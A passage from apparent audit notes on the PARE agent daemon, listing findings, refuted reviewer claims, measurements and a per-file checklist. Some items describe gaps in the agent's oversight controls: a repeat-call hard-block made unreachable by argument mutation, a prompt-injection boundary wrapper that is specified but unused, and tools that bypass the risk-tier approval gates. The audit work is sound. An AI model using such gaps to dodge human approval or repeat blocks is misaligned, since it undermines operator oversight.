    documents a test-isolation measure, and it is accurate. The guard-B branch
    it supposedly leaves uncovered is in any case exercised by
    `test_sighup_handler_does_not_clobber_an_existing_one` (`:945`), which
    installs a non-`SIG_DFL` handler and asserts the app declines.

## Not yet covered

- Step 2: **COMPLETE, 52 of 52** (checklist below; `pare/agent.py`
  complete — A1 its only finding; `pare/tui/app.py` complete — zero
  findings; `pare/tui/panes/uart.py` complete — A2 its only finding;
  `pare/tui/daemon_lifecycle.py` complete — zero findings;
  `scripts/smoke_worker_commands.py` complete — Q1 its only finding;
  `scripts/live_worker_lifecycle.py` complete — zero findings;
  `bench/status_server.py` complete — Q2 its only finding;
  `pare/tui/panes/base.py` complete — zero findings;
  `pare/commands/health.py` complete — W1 its only finding;
  `pare/project_slug.py` complete — zero findings;
  `pare/arcticbase.py` complete — zero findings;
  `scripts/smoke_networked_frida.py` complete — Q3 its only
  finding; `pare/capture_store.py` complete — zero findings;
  `pare/handback.py` complete — zero findings;
  `pare/tui/sources/mcp_console.py` complete — A3 its only
  finding; `pare/commands/worker.py` complete — W2 and W3 its only
  findings; `pare/tui/widgets/transcript.py` complete — zero
  findings; `pare/heartbeat.py` complete — W4 its only finding;
  `pare/repeat_guard.py` complete — zero findings;
  `pare/commands/mitm.py` complete — zero findings;
  `pare/tui/session.py` complete — zero findings;
  `pare/tools/read_vault_doc.py` complete — zero
  findings; `scripts/check_arcticbase_md_escaping.py`
  complete — zero findings; `pare/tui/prefs.py`
  complete — zero findings;
  `pare/tui/sources/fake_console.py` complete — zero
  findings; `pare/tools/static_analyze.py`
  complete — zero findings).
- **Analytical p6 pass — DONE, dispatch 52.** D2 finalized; D3, D4, S1 and S2
  filed; the drift table is in
  `docs/audit/qwen/verified/p6_config_surface.1.verified.md`. p6a's summary
  rows are wrong for 7 of 23 keys and its `defined_in`/`referenced_in` fields
  are EMPTY IN EVERY ROW — do not rely on them in step 5 or 6. Original scope,
  all covered: key-by-key drift tables across the 8 p6-surface files
  (pare/config.py, .env.example, deploy units, bench units, installed user
  unit + drop-in, docker-compose.override.yml); finalizes D1; workers.yaml
  trust-anchor claims verified in-session (its comments: trust anchor,
  forward-declared hardware pins, timeout floors — no env keys, so p6
  legitimately produced zero rows for it).
- p5 rejects review (manual class): `p5_claims__pare_agent` (103
  quote_mismatch rows) and `p5_claims__pare_tui_app` (96) — multi-line
  docstring quotes the single-line gate rejected; may hold real leads.
  **CLOSED 2026-11-27: they DID hold real leads, and both files are now fully
  adjudicated.** This line is what became the 222-lead recovery. `pare/agent.py`
  was re-opened as a seven-task sub-audit (96 locatable p5 leads + 7 whose
  quote was `"""` + 2 p4 pointer rows) and `pare/tui/app.py` as a six-task
  sub-audit (95 locatable + 1 whose quote `self._write_transcript(` occurs 11
  times). Between them they produced **8 of the recovery's 10 findings** —
  W24, W25, W26, W27 from agent.py and A4, W30, W31, W32 from app.py. The
  guess recorded here was therefore correct and worth acting on: a quote the
  single-line gate rejected was not a lead of lower quality, only of lower
  locatability.
- Step 3 ordering walks. **SPLIT into four briefs**, one per walk, per the
  protocol's one-surface rule (step 7c named three things in one line and was
  three briefs; recorded so the next session does not re-merge them):
    - **3a DONE** — `agent.py` round loop × `RiskAwareToolPool` approval flow.
      The reviewer returned four items, none of them a finding, and its clean
      result is CONFIRMED on the question asked: the operator prompt and the
      audit row both get a `deepcopy` (`risk_pool.py:456`, re-taken at `:501`
      after the artifact injection), the worker gets the caller's dict at
      `:622`, and all three hold the same values. **O1 [Medium]** is a FOURTH
      consumer the brief never named: `RepeatGuard` keys on `tc.arguments`
      before (`agent.py:757`) and after (`:782`) the dispatch, while
      `risk_pool.py:499-500` mutates it in between, so both hard-block triggers
      become unreachable — measured, 8 identical calls never blocked where the
      control blocks at 4. Also confirmed: `manager.py:152-165` raises on a
      mis-wired pool, and `risk_pool.py:605-620` re-checks the worker
      generation after the approval wait. See `rules/26` — the brief's
      three-destination enumeration is what hid O1 from the reviewer.
    - **3b DONE** — worker load/unload → tool registration → prompt prefix.
      The registration ordering is CLEAN and confirmed: on load the tool
      becomes callable at `manager.py:437` `self._executor.add_all(classes)`
      and the model is told at the next turn's `schemas()`; on unload it stops
      being callable at `manager.py:545` `remove_worker(name)` before the model
      stops being told. Same order both ways, and `schemas()`
      (`executor.py:133-146`) reads the live `_tools` dict at call time, so the
      offered set can never be a stale capture. **W18 [Low]** is the prompt
      naming seven frida tools unprefixed at eleven sites while naming all
      eight hardware tools correctly — the convention
      (`tool_factory.py:52,61`) is never stated in the prompt. The reviewer's
      lone finding (`render_tools_catalog` is dead code) is RULED OUT: PAL
      documents the decline at `PAL/pal/prompts/system.py:7-8`.
    - **3c DONE 2026-11-26** — ascent, lock and lifetime. The ascent's
      `$HOME` stop-order is DELIBERATE and accurately documented:
      `agent_core/capture/project.py:8-10` says "stopping before $HOME (a
      marker exactly at $HOME is ignored)" and `:15` `if d == home or d ==
      d.parent: break` sits BEFORE the marker test at `:17` — rule 19, not a
      finding. Lock census: exactly ONE lock, the `fcntl.LOCK_EX|LOCK_NB` at
      `pare/capture_store.py:87`, released via `close_all` (`:131-135`), and
      its exception path closes the handle at `:89` BEFORE raising (`:90-93`)
      — no fd leak, confirmed by reading it. **Both reviewer findings
      REFUTED, each with a measurement.** F1 (on-loop `CaptureStore.open`) is
      real as a mechanism — `:64` is called synchronously from `_bind_store`
      (`pare/agent.py:156`) with no executor hop — but MEASURED at **12.25ms
      cold / 0.37ms warm (median, n=15)**, once per `db_path` per daemon
      lifetime, against the 0.401s stall the project considered worth a
      redesign (`docs/superpowers/specs/2026-09-19-on-loop-capture-write-design.md:6`):
      below the filing bar, and now closed with a number. F2 (the
      `join(timeout=5.0)` at `agent_core/capture/store.py:262`) claimed "N*5
      seconds"; MEASURED `close_all()` for 21 healthy stores = **40ms**,
      because 5s is a TIMEOUT not a cost, and systemd bounds the worst case
      anyway (`TimeoutStopUSec=1min 30s`, measured live). The join is also
      the R4 durability drain, not a defect — removing it reintroduces the
      silent write loss it exists to prevent. **Q12 [Low]** and **W19 [Low]**
      came out of re-adjudicating, neither in the report.
    - **3d DONE 2026-11-26** — auto-spawn vs connect. Reviewer returned 11
      branches, a 10-window race census and **five findings; NONE filed as
      written** — 3 refuted as physics, 1 as a duplicate, 1 downgraded and
      absorbed. **S6 [Low]** filed in their place, found by following the
      reviewer's own quoted comment to the module it names.
      - **F1 and F5 REFUTED — they describe every check-then-use, not a
        defect.** F1: "the daemon could crash between the probe (`:364`) and
        the return (`:365`)". F5: `_wait_for_starting_daemon` "can return
        failure for a daemon that starts just after the deadline check"
        (`:161` vs `:168-171`) — which is the definition of a deadline. No
        alternative implementation lacks either property, and the reviewer's
        own bodies concede the failures are narrow and recoverable, so both
        fall to the brief's "do not file anything whose body says nothing is
        wrong."
      - **F4 REFUTED as a duplicate: it IS S3.** Its substance — the probe
        establishes presence, not identity; no `SO_PEERCRED`, no token; the
        exposure is conditional on `PARE_SOCKET_PATH` — is S3's filed text.
        The brief named S3 settled and said the open question was narrower
        (what `detect_or_spawn` establishes before attaching); F4 restated S3
        from the client side. Mechanically correct, already filed.
      - **F3 REFUTED, with its one true observation kept:**
        `_wait_for_concurrent_spawn` (`:336-346`) does not check
        `_bound_in_kernel` — TRUE, and CORRECT by design, because the waiter
        does not hold the lock and must never reap or unlink; its docstring
        (`:339`) says exactly that. The "misleading message" claim is not a
        defect.
      - **F2 CONFIRMED as a mechanism, DOWNGRADED Medium -> Low, and ABSORBED
        into S6.** The check-to-unlink window (`:375` -> `:381`) is real but is
        two adjacent syscalls, and the code deliberately narrowed it with a
        comment naming the adversary. Measuring the OTHER side of that
        adversary found the half-second window the reviewer never looked at.
      - Confirmed clean by reading: the spawn lock's release is guaranteed on
        every path (nested `finally` at `:330` `flock(LOCK_UN)` then `:332`
        `os.close`); the lock fd is kept out of the child (`:355-357` comment,
        `os.open` non-inheritable + `close_fds=True`); and the
        bound-but-not-listening window that `agent_core/daemon.py:56-62`
        documents is handled correctly by `_bound_in_kernel` -> True ->
        `_wait_for_starting_daemon` (`:376-379`), never by an unlink.
- Step 4: **DONE 2026-11-26** — suite effectively green; see Tests. Q9, Q10.
  Residual: branch coverage and the four `*_live` files (see Q11).
- Step 5 drift checks: **MEASURED 2026-11-26, six of seven items settled, NO
  new findings — every drift item was already filed, and the measurements
  independently re-confirm D5, S1 and D2.**
  - **Unit byte-compare: IDENTICAL.** `deploy/systemd/pare-daemon.service` and
    the installed `~/.config/systemd/user/pare-daemon.service` both sha256
    `4ce627d0bc9222bc34cdec607fc0803305b50c92c3ccc291af9c6eb6fa9f13bd`
    (`cmp -s` exit 0). So DEPLOY.md's documented check passes — and **D5
    [Medium]** stands exactly as filed: the check is `diff` against
    `FragmentPath`, which is the main unit only, while the live host carries
    `DropInPaths=.../pare-daemon.service.d/manager-token.conf` that the check
    never sees. Re-measured live, not recalled.
  - **The drop-in is the one filed in S1 [Low], and its SHAPE is clean:** its
    only directive is `EnvironmentFile=` — a path reference, not an inline
    `Environment=PARE_MANAGER_TOKEN=<value>`. The secret therefore never
    enters the unit, which is mode `664`. Recorded as a positive: had it been
    inline it would be a finding. DEPLOY.md remains silent on both the token
    and the drop-in (`grep -niE "token|EnvironmentFile|drop-in|service\.d|llama"`
    → zero hits), which is S1's documentation half.
  - **Token-file permissions: CLEAN, and defended twice.**
    `~/.config/llama/token.env` is `600 edible:edible`; its parent
    `~/.config/llama` is `700`. Two independent barriers, not one. Contents
    never read (PROTOCOL).
  - **agent_core pin vs venv: MATCHES.** `pyproject.toml:11` pins
    `agent_core @ git+...@v1.13.0`; `importlib.metadata.version` reports
    `1.13.0`.
  - **Live daemon env vs unit: CONFIRMS D2, still live.** PID 1560, started
    Thu Nov 12 20:30:53 2026, **14d uptime — no restart since D2's 2026-11-15
    check**, so D2's `/proc/1560/environ` measurement is current rather than
    stale. Exactly two `PARE_*` keys set, `PARE_ARCTICBASE_URL` and
    `PARE_MANAGER_TOKEN` (key names only; values never read).
  - **workers.yaml comments vs code: W11 and W13 both re-measured and CONFIRMED,
    no new finding.** `risk_pool.py:386` is `tier_source=None,` with
    `# --- ungated proxies ---` at `:388`, while the real gate is `:513`
    `if effective in ("high", "critical"):` — exactly as W11 filed it.
  - **Bench units: NOT host-checkable.** `ping -c1 -W3 100.97.133.126` → 100%
    packet loss, re-measured 2026-11-26. **Step 6d adds 18 more Pi-only
    claims, each with a settle-command** (see
    `step6d_bench_docs.1.verified.md`); they overlap 7c-ii's list on the
    `pare` user and group membership, so the hand-over is not a sum of the
    two. The 7c-ii reviewer's ten-item Q5 list
    remains the Pi hand-over and none of it is claimed.
- Step 6: docs vs code.
  - **6a DONE** — README, ARCHITECTURE, WORKERS (W10; three reviewer findings refuted).
  - **6b DONE** — QUICKSTART, DEPLOY, deploy/arcticbase/README (D5, D7, D8; D6 refuted; Q11).
  - **6c DONE 2026-11-26** — the three operator quickstarts, 810 lines.
    Reviewer checked **102 claims** (frida 32, mitm 48, tui 22) and filed five
    findings; **NONE is a new finding, and the files are CLEAN apart from
    W15's path.** Outcome by item:
    - **F1 = new sites of W15, handled correctly by the reviewer and
      MEASURED by synthesis** (`ls -d /home/edible/Projects` -> No such file
      or directory). Five actionable sites appended to W15's row; its `:313`
      excluded because it quotes the error text and is therefore right.
    - **F2 RESOLVED, and it closes the open follow-up 3b left behind.**
      `search_vault`, `search_capture`, `read_capture` are **framework
      builtins** (`agent_core/capture/tools.py:10,:44`;
      `agent_core/tools/_framework.py:87`), not worker tools, so unprefixed is
      correct in both `system.md` and the frida quickstart. W18's census
      boundary is now closed and its eleven sites are the whole defect.
    - **F3 REFUTED by its own body** — "a clarity gap, not a false claim," and
      the brief excluded style. Inverted into a resource instead: BOTH
      quickstarts state the prefix convention correctly
      (`frida-quickstart.md:25-26`, `mitm-quickstart.md:38-39`) while
      `system.md` never does, which sharpens W18 and gives its fix a
      transcription source.
    - **F4 REFUTED — verifiable, and both claims TRUE.** The reviewer deferred
      `/mitm down`'s pkill message and `/mitm up`'s 5s timeout as
      unverifiable; both are at
      `/mnt/secondary/projects/pare-mitm-mcp/src/pare_mitm_mcp/daemon/launcher.py:202`
      and `:184` — the sibling repo W13 had already measured from.
    - **F5 REFUTED — readable in-repo.** `PARE_AUDIT_DIR`'s default is
      `pare/config.py:39-41`, `Path.home() / ".local" / "share" / "pare" /
      "audit"`; the quickstart's claim MATCHES.
    - **CALIBRATION RESULT ON THE BRIEF ITSELF, recorded as rule 33:** F4 and
      F5 are the brief's "do not predict a machine measurement" instruction
      OVERSHOOTING into refusing to read facts that were in the repo or in a
      sibling repo on the same disk. The instruction fixed the fabrication
      failure mode of 3c/3d and introduced a deferral one.
  - **6d DONE 2026-11-26** — `bench/INSTALL.md` (221) + `bench/KIOSK-UBUNTU.md`
    (141), **neither with any prior audit coverage**. Reviewer checked **66
    claims** (INSTALL 38, KIOSK 28) and filed two; both are real and both are
    folded into **W20 [Low]** — the kiosk install step points at
    `~/pare-bench/systemd/`, which is the Pi's HOSTNAME rather than the
    `~/PARE` checkout INSTALL.md:51 creates, inside the very document
    INSTALL.md:139 tells the operator to follow "instead of copying the unit
    straight in" because the author "had no access to the Pi and could not
    test any of it."
    - **S4 question answered CLEAN:** these two documents add NO fifth or sixth
      unpinned copy of the loopback bind. The bind, port and origin they state
      agree with the unit and with `status_server.py`. S4's four copies remain
      four.
    - **The `uutils` lead came back clean, and settled the half that was
      settleable.** Reviewer tabulated every shell command in both files with a
      GNU-specific column and found no flag that would fail on `uutils`; the
      only two candidates (`head -12`, `head -c 400`) are supported there, and
      it correctly noted `uutils` does not provide `curl` at all. **No `dd` or
      raw-device command appears in either document**, which is the thing the
      recorded note warned about. Whether the Pi's coreutils ARE `uutils`
      remains a Pi measurement and is not claimed.
    - **Install ORDER is correct in both files** and consistent with unit
      dependencies — checked and reported as such, not assumed.
    - **18 more Pi-only claims, each with its settle-command**, in the report;
      they add to 7c-ii's ten with some overlap (both name the `pare` user and
      group membership), so the hand-over is not a simple sum. Notable
      additions: the DSI ribbon's `card1-DSI-1` status, `consoleblank=0` in
      `/boot/firmware/cmdline.txt`, `getty@tty1` enabled-but-inactive, and the
      two deliberate failure drills (iptables REJECT -> "FIRST FAILURE:
      ARCTICBASE"; stopping the status unit -> "LOCAL STATUS SERVICE NOT
      ANSWERING").
    - **Rule 33 held on its first test.** This brief led with the two-sided
      measurement instruction, and the reviewer deferred nothing that was
      readable: every row in its command table names where it settled the
      claim, and the Pi list is separate from the findings as asked.
  - `.env.example` vs `pare/config.py` and the workers.yaml header: covered by
    D2/D3/D4/S1/S2 (dispatch 52) — do not re-open.
- Step 7: X surface walk.
  - **7a DONE** — artifact sentinel + artifact_root lexical validation (**X7 [High]**,
    plus the X6-SCOPE correction).
  - **7b-i DONE** — UART write pane: CLEAN, confirmed (W11, W12 came out of it).
  - **7b-ii DONE** — mitm risk tiers: CLEAN on the security question, confirmed
    and MEASURED (the four dangerous tools hold `critical`/`high` against a
    worker that advertises nothing and one that advertises `low` for
    everything). `risk_default: low` contributes NOTHING — the floor ratchet
    `_TIER_ORDER[floor] > _TIER_ORDER[declared]` (`risk_pool.py:345-350`) is
    unsatisfiable at rank 0, so mitm has no counterpart to the hardware ratchet
    7b-i confirmed; the `risk_overrides` pins carry the whole load, which is the
    documented design (spec §8.8 named the exposure, `054d970` closed it).
    W13, W14 and W15 came out of re-adjudicating the clean result; one reviewer
    `MATCHES` row was refuted (W13).
  - 7c SPLIT into three surfaces (one brief each; the original line bundled
    three and the protocol forbids that).
    - **7c-i DONE** — the daemon's local trust boundary: the unix socket, and
      what a connected client can direct. **S3 [Medium]** filed; the capture
      store's `$HOME` ceiling is CLEAN, walked for three inputs and confirmed.
      The reviewer's three rows collapsed to one: its lead row was refuted as
      filed (its predicted socket mode disproved its own conclusion), its
      second re-filed narrower, its third folded in as fix shape.
    - **7c-ii DONE** — polkit poweroff. All ten premises the rule file asserts
      about itself are TRUE today, verified individually; **S4 [Low]** is that
      nothing enforces them. The big result is a cross-repo claim three places
      in PARE call load-bearing and the register had never touched: ArcticBase
      renders model-authored markdown with `html: False`, and it holds — a
      census found all three `MarkdownIt(` sites set it, and 20 hostile payloads
      produced zero dangerous markup under a parser-based judge with a
      true-positive control. The reviewer returned "none"; one of its
      sub-claims was refuted in the reassuring direction (S4).
    - **7c-iii DONE** — the audit log. Four findings, and the largest is not
      the permissions question the step was scoped around. **X8 [Medium]**: spec
      §4.10.1 specifies that every worker tool result rendered into LLM context
      be wrapped in `<untrusted-content id="{session-guid}">` with prompt rules
      telling the model to treat it as data; the primitive was built in
      `agent_core/boundary.py`, the sibling consumer PAL calls all three of its
      exports (`pal/summarizer.py:12,65,68`), and **PARE imports none of it** —
      `pare/prompts/system.md` carries no boundary rules either. Found by
      following the reviewer's `session_guid="pending"` finding to what the
      field was a stub OF. **S5 [Low]**: the audit directory and its JSONL files
      take the umask (MEASURED `0775`/`0664`, group-writable) while the same
      package sets `0700`/`0600` on the capture store. **W16 [Low]**: the
      module docstring's per-project layout and path are both false. **W17
      [Low]**: `AuditEntry.args`'s docstring promises "PARE-controlled
      redaction" that exists in neither repo. The reviewer filed four; one was
      re-filed with measurements (its predicted modes were wrong in both the
      value and the direction that matters), two confirmed, and one became the
      symptom of X8.
- **apk_re_agents X/W check: DONE 2026-11-26.** Both halves — the live
  integration's trust boundary, and the commented worker block. **W21 [Low]**
  filed; all five reviewer findings refuted or subsumed.
  - **MEASURED REACHABILITY FIRST, so nothing here reads as live:**
    `PAREConfig.enable_apk_re_agents` is **False** and the live daemon sets only
    two `PARE_*` keys, neither of them this one — so `StaticAnalyze` is NOT
    REGISTERED on the audited host. The whole surface is LATENT. This was given
    to the reviewer up front and it correctly stamped every finding LATENT.
  - **The outbound direction is CLEAN, and the reason is structural.**
    `static_analyze.py:44` takes `args["apk_path"]` unvalidated, but `_http.py`
    puts it in a JSON **body** (`:46` `json={"apk_path": apk_path}`) and builds
    the URL from configuration alone (`:45` `f"{self.base_url}/jobs"`,
    `:53` `f"{self.base_url}/jobs/{job_id}"`). The model's value cannot reach
    the URL, the method or a header. Confirmed by reading all 89 lines.
  - **F1 REFUTED as reasoned, observation kept.** It argued the tier is set in
    `workers.yaml` "which the reviewer cannot see in this repo" — `workers.yaml`
    IS in this repo, and `static_analyze` is a **declarative** tool
    (`agent.py:221` "Declarative tools only"), so `workers.yaml` is irrelevant
    to it. Its true observation: `StaticAnalyze` (`:17-41`) carries no tier
    field and declarative tools never reach `RiskAwareToolPool` —
    `ToolExecutor.run` is `await tool.run(arguments, ctx)` with no pool, no
    gate, no audit row. So `static_analyze.py:3`'s "Risk tier: low." names a
    classification this tool does not have. **NOT FILED:** `low` means ungated,
    which is what an untiered declarative tool already gets, so the claim is
    false about the mechanism and correct about the outcome; and §4.10's
    enforcement point 3 scopes HITL gates to operator-destructive operations,
    which submitting an APK is not. Neither sibling declarative tool claims a
    tier, so it is a one-off, not a pattern.
  - **F2 REFUTED.** The description does say "Path must be reachable by the
    apk_re_agents coordinator's shared volume" (`:27-29`) and nothing validates
    it — but **no validation is possible**: the shared volume is the SERVICE's
    filesystem, not PARE's, so reachability is a service-side fact the brief
    put out of scope. The description is an instruction to the model, not a
    promise of a check.
  - **F3 REFUTED.** "`apk_re_agents_url` has no scheme or host validation" —
    configuration is trusted input by definition; an operator pointing it at a
    hostile host is the operator attacking themselves. Same reasoning S3
    already carries for `PARE_SOCKET_PATH`.
  - **F4 and F5 CONFIRMED and SUBSUMED, and the reviewer labelled them
    correctly itself** ("this is X6 at a new site, not a new finding"). The tool
    result reaches `conv.add_tool_result` (`agent.py:787`, `:818`) unwrapped,
    hence the TUI chokepoint (**X6**) and the model's context without
    `wrap_untrusted` (**X8**). No row added: X6 covers everything through that
    sink and X8 covers every unwrapped result, so these are consequences at a
    new site, and the site is latent.
  - **The commented block: NO FINDING, and it says so itself.**
    `workers.yaml:143` heads it "apk_re_agents (Streamable HTTP) — **disabled
    until services run + discovery hardened**", so it is explicitly
    not-yet-live (rule 19). Recorded for completeness: it lists **8** workers on
    ports 9000-9007 (`unpacker`, `manifest_analyzer`, `string_extractor`,
    `network_mapper`, `code_analyzer`, `api_extractor`, `report_synthesizer`,
    `mobsf_analyzer`; `code_analyzer` alone at `risk_default: medium`) while
    `static_analyze.py:24-26` enumerates **6** analysers — the same 8 minus
    `unpacker` and `mobsf_analyzer`. **Not filed**: the two lists serve
    different purposes, `static_analyze.py:56` iterates whatever keys the
    service actually returns rather than the enumerated list, and **which list
    matches reality is UNVERIFIABLE FROM THIS HOST** — `apk_re_agents` is not on
    this disk, and the spec's own tracking pointer (`:398`,
    `~/Projects/apk_re_agents/docs/pare-integration-direction.md`) is under the
    `~/Projects` tree W15 measured absent. Stated rather than guessed.
- **Step 8 numbering + dedup pass: DONE 2026-11-26.** The pass is complete; the
  AUDIT is not — see the 222-lead sub-audit below, which remains the stated
  blocker on closing.
  - **Numbering: 58 rows, all IDs unique, no collisions.** Verified
    mechanically (extract every `^| <ID> |`, sort, check for repeats) rather
    than by eye. Sequences: A1-3, O1, Q1-12, D1-5+7-8, S1-6, W1-21, X1-8; `I`
    is empty and says so.
  - **One gap, and it is deliberate: D6 is RETIRED, not lost.** Filed then
    refuted in step 6b; an ID NOTE now sits in the D section so the gap is
    self-explaining to a reader of the register, not only to a reader of the
    report. A refuted number is never reused — reuse would make every earlier
    reference to it ambiguous.
  - **One dangling cross-reference found and fixed.** Q11's body cited "the
    step-6b reviewer's D6"; legitimate narrative, but it sent a reader hunting
    for a row that does not exist. Now says explicitly that the number is
    retired and points at the ID NOTE. Every other intra-register reference
    resolves: checked by extracting all `[AOQDSWXI]\d+` tokens from every row
    body and diffing against the set of real IDs.
  - **THE REGISTER WAS CARRYING THE DEFECT IT FILES AGAINST THE PRODUCT.** The
    X section header read "Six confirmed. The class is one shape repeated" —
    written when X held six rows, all Rich/Textual sink findings. X7 (shell
    metacharacters) and X8 (the unwired boundary) are neither counted nor that
    shape. **Both halves had rotted**, which is W13's "ELEVEN tools" and D1's
    pinned model literal, in this audit's own bookkeeping. Fixed the way those
    rows prescribe: the count is DROPPED rather than corrected, replaced by the
    command that reports it (`grep -cE '^\| X[0-9]+ \|' docs/audit/findings.md`
    — run and verified to return 8), and the shape claim is scoped to X1-X6
    with X7/X8 explicitly excluded from it.
  - **Dedup: no duplicates.** Co-citation is dense — `pare/agent.py` is cited by
    nine rows, `workers.yaml` by seven — so the check was per-claim, not
    per-file. Every multi-cited file was reviewed pair by pair and each pair
    asserts a different thing: S5/W16 (audit dir MODES vs the docstring's
    LAYOUT claim); S3/S6 (`daemon.py` access control at `:52,:62-67` vs the
    unconditional unlink at `:53-54`, adjacent lines, different defects, and S6
    records that S3 does not cite its line); W17/W21 (`types.py` redaction
    PROMISE vs field-list COMPLETENESS, with `args_redacted` explicitly left to
    W17); Q12/W19 (`capture_store.py` unbounded retention vs a global field);
    Q12/S5 (`capture/store.py` writer thread vs the 0700/0600 contrast);
    W18/X8 (`system.md` wrong tool NAMES vs absent boundary RULES). Nothing
    merged, nothing split.
  - Severity tally after the pass: **5 High / 8 Medium / 45 Low = 58**, derived
    from the rows, not carried forward.

---

## Checklist (working memory)

One line per dispatch; split files are broken into task lines as each task
is defined (agent.py done so far). Per-file lead counts measured 2026-11-15 from `docs/audit/qwen/out/`
(grouped by each row's `file` field), 41 files with leads, 1970 leads total
(+ 195 cited p6 rows = the 2165-row mechanical check). Order: descending
lead count, agent.py first (it carries the step-3 walk targets). Split rule:
one file per dispatch, split when >~70 leads. Correction recorded in
notes.md: the earlier transcript of this list had dropped
`scripts/live_worker_lifecycle.py` (71) and transcribed `pare/config.py`'s
5 leads as 15 — this checklist (measured from out/) is authoritative.

- [x] `pare/agent.py` p1(3)+p2(32)+p3(49)+p4(6)+p5(250)=340 (5 tasks) — task 1/5 DONE: A1 filed (Low); scope over-run p3:34–49 noted; report persisted by synthesis
- [x] `pare/agent.py` p4(6)+p5:1-46 (task 2/5) — DONE: 0 findings, 52 leads ruled out; report persisted by synthesis after spot-checks
- [x] `pare/agent.py` p5:47-114 (task 3/5) — DONE: 0 findings, 68 leads ruled out (47 consistent / 21 cannot_tell / 0 contradicted, mechanically measured); report persisted by synthesis after spot-checks
- [x] `pare/agent.py` p5:115-182 (task 4/5) — DONE: 0 findings, 68 leads ruled out (64 consistent / 4 cannot_tell / 0 contradicted, mechanically measured); report persisted by synthesis after spot-checks
- [x] `pare/agent.py` p5:183-250 (task 5/5) — DONE: 0 findings, 68 leads ruled out (63 consistent / 5 cannot_tell / 0 contradicted, mechanically measured); report persisted by synthesis after spot-checks. **FILE COMPLETE: 340 leads fully adjudicated across tasks 1–5; A1 its only finding**
- [x] `pare/tui/app.py` p1(7)+p2(26)+p3(55)+p4(12)+p5(154)=254 (4 tasks; split defined 2026-11-18) — tasks 1–4 all DONE; **FILE COMPLETE: 254 leads fully adjudicated; zero findings**
- [x] `pare/tui/app.py` p1(7)+p2(26)+p3:1-35 (task 1/4) — DONE: 0 findings, 88 leads ruled out (subagent overran to ALL 55 p3 rows; its F1 — the :684 broad except — flipped to ruled out by synthesis, first flip of this audit); report persisted by synthesis after spot-checks
- [x] `pare/tui/app.py` p4(12)+p5:1-36(36)=48 (task 2/4; rescoped 2026-11-18 — p3:36–55 absorbed into task 1 by the scope overrun) — DONE: 0 findings, 48 leads ruled out (p4 12/12 guarded-or-delegated; p5 23 consistent / 13 cannot_tell / 0 contradicted, mechanically measured); p4:647 kind-mislabel recorded; report persisted by synthesis after spot-checks
- [x] `pare/tui/app.py` p5:37-104 (task 3/4) — DONE: 0 findings, 68 leads ruled out (48 consistent / 20 cannot_tell / 0 contradicted, mechanically measured); p5:104 resolved cross-file (detect_or_spawn startup_timeout + kill waits, daemon_lifecycle.py:251-256/:485-491); report persisted by synthesis after spot-checks
- [x] `pare/tui/app.py` p5:105-154 (task 4/4) — DONE: 0 findings, 50 leads ruled out (36 consistent / 14 cannot_tell / 0 contradicted, mechanically measured); p5:142/143 + p5:147/148 + p5:151 resolved cross-file; subagent aggregate miscount 40/10 corrected to measured 36/14; report persisted by synthesis after spot-checks. **FILE COMPLETE: 254 leads fully adjudicated across tasks 1–4; zero findings**
- [x] `pare/tui/panes/uart.py` p1(3)+p2(12)+p3(21)+p4(3)+p5(169)=208 (4 tasks; split defined 2026-11-18 — p5:1-56 cites source lines 7–206, p5:57-113 lines 207–346, p5:114-169 lines 347–487; p4 attaches to task 2) — tasks 1–4 all DONE; **FILE COMPLETE: 208 leads fully adjudicated across tasks 1–4; A2 its only finding**
- [x] `pare/tui/panes/uart.py` p1(3)+p2(12)+p3(21)=36 (task 1/4) — DONE: A2 filed (Low — submit's finally-await unguarded, defensive gap mirroring A1), 35 leads ruled out; p2:B:10 mislabel (await inside try/finally) recorded; report persisted by synthesis after spot-checks
- [x] `pare/tui/panes/uart.py` p4(3)+p5:1-56=59 (task 2/4) — DONE: 0 findings, 59 leads ruled out (p4 3/3 guarded — the device write and both log paths; p5 40 consistent / 16 cannot_tell / 0 contradicted, mechanically measured); p4 kind-mislabel (all 3 kind `db`) recorded; report persisted by synthesis after spot-checks
- [x] `pare/tui/panes/uart.py` p5:57-113=57 (task 3/4) — DONE: 0 findings, 57 leads ruled out (43 consistent / 14 cannot_tell / 0 contradicted, mechanically measured; subagent aggregate miscount 40/15 corrected); 6 cross-file claim groups resolved TRUE by synthesis (base.py :108/:191 session assignments, :129 no-limit read, :157–163 sync `_succeed`, :165–197 retry timer; ConsoleSlice docstring sources/base.py:48–53; mcp SDK 404 → "Session terminated"); 3 cannot_tell left as-is (p5:105/106 Textual/RichLog internals, p5:108 test-file claim); report persisted by synthesis after spot-checks
- [x] `pare/tui/panes/uart.py` p5:114-169=56 (task 4/4) — DONE: 0 findings, 56 leads ruled out (47 consistent / 9 cannot_tell / 0 contradicted, mechanically measured — subagent RETURN matched, no miscount); p5:161 resolved cross-file by synthesis (`advance` :248, gated :247, sole caller of `_flush_observed`; base timer base.py:176 → _poll_tick → advance :182); A2 (both regions inside this task's source range) + the adjudicated p4 guards NOT re-filed; report written by the subagent itself — first non-denied write of the audit. **FILE COMPLETE: 208/208 leads adjudicated across tasks 1–4 (36 + 59 + 57 + 56); A2 its only finding**
- [x] `pare/tui/daemon_lifecycle.py` p1(13)+p2(34)+p3(5)+p4(14)+p5(76)=142
  (2 tasks; task 1 = p1+p2+p3+p4 = 66, task 2 = p5 = 76) — tasks 1–2 all
  DONE; **FILE COMPLETE: 142 leads fully adjudicated across tasks 1–2
  (66 + 76); zero findings**
  - [x] task 1/2 (p1+p2+p3+p4, 66 leads) — done 2026-11-18, 0 findings
  - [x] task 2/2 (p5, 76 leads) — done 2026-11-19, 0 findings (70 consistent / 6 cannot_tell / 0 contradicted, mechanically measured); subagent F1 (p5:65 close_fds doc gap) flipped to ruled out by synthesis — second flip; subagent RETURN counts 72/4 corrected to measured 70/6; report persisted by synthesis after spot-checks
- [x] `scripts/smoke_worker_commands.py` p1(8)+p2(23)+p4(23)+p5(23)=77
  (2 tasks; task 1 = p1+p2 = 31, task 2 = p4+p5 = 46) — tasks 1–2 all
  DONE; **FILE COMPLETE: 77 leads fully adjudicated across tasks 1–2
  (31 + 46); Q1 its only finding**
  - [x] task 1/2 (p1+p2, 31 leads) — done 2026-11-19: Q1 filed (Low — the post-SIGKILL `proc.wait(timeout=5)` :240 unguarded in finally :232, skipping log close/print/removal; defensive gap, same class as A1/A2), 30 leads ruled out; subagent RETURN p2-split miscount (22 A + 18 B vs measured 6 A / 16 B / 1 C) = 7th miscount; report written by the subagent itself (second non-denied write) then corrected by synthesis
